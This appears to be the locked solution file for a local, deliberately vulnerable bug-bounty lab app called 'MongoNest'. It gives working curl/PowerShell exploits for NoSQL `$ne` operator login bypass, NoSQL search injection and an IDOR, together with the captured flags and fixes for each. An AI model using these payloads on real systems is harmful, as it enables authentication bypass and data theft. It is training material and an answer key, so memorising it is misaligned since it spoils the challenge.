# MongoNest — Solution

> Locked until every bug is found (or you give up). Unlock with
> `bountylab solution mongonest`.

Start with `bountylab start mongonest` and open `http://127.0.0.1:18094`.

---

## 1. `nosql-login-bypass` (critical, CWE-943, 500 points)

**Root cause:** `findOne({ email, password })` with the raw JSON body, so
objects become Mongo operators.

```powershell
@'
{"email":{"$ne":null},"password":{"$ne":null}}
'@ | Set-Content -Encoding ascii m.json
$login = curl.exe -s -X POST http://127.0.0.1:18094/api/login -H "Content-Type: application/json" --data-binary "@m.json" | ConvertFrom-Json
$login
$admin = $login.token
curl.exe -s http://127.0.0.1:18094/api/admin/panel -H "Authorization: Bearer $admin"
```

The first matching document is the admin:

```
FLAG{n0sql_l0g1n_byp4ss_0p3r4t0r}
```

**Fix:** coerce to strings (`String(body.email)`), reject objects, and compare
hashed passwords in code.

---

## 2. `nosql-search-all` (high, CWE-943, 400 points)

**Root cause:** `query.title = req.query.title` with Express' extended
parser - `?title[$ne]=x` becomes `{ $ne: 'x' }` - and there is no owner
filter.

```powershell
$token = (curl.exe -s -X POST http://127.0.0.1:18094/api/login -H "Content-Type: application/json" -d "{\"email\":\"alice@test.local\",\"password\":\"Alice#2026\"}" | ConvertFrom-Json).token
curl.exe -g -s "http://127.0.0.1:18094/api/notes?title[`$ne]=x" -H "Authorization: Bearer $token"
```

(`-g` stops curl from globbing the brackets; the backtick escapes `$` in
PowerShell. In Burp just send `?title[$ne]=x`.)

The admin's note appears:

```
FLAG{n0sql_s34rch_r3turns_4ll_n0t3s}
```

**Fix:** cast the parameter to a string, refuse objects, and always add
`owner: user.email` to the query.

---

## 3. `note-idor` (high, CWE-639, 300 points)

**Root cause:** `/api/notes/:id` looks up by id only.

```powershell
curl.exe -s http://127.0.0.1:18094/api/notes/2 -H "Authorization: Bearer $token"
```

```
FLAG{n0t3_1d0r_4g41n}
```

**Fix:** `findOne({ id, owner: user.email })`.
